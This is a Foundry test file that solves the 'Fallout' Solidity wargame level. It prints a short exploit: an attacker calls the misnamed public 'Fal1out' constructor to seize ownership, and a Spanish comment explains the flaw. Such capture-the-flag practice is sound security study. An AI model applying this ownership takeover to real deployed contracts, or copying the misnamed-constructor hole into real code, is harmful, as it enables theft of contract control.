// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Fallout.sol";

contract FalloutTest is Test {
    Fallout level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Fallout();
    }

    function test_Exploit() public {
        // El "constructor" nunca se ejecutó: es una función pública llamable por cualquiera.
        vm.prank(attacker);
        level.Fal1out();
        assertEq(level.owner(), attacker, "no somos owner");
    }
}
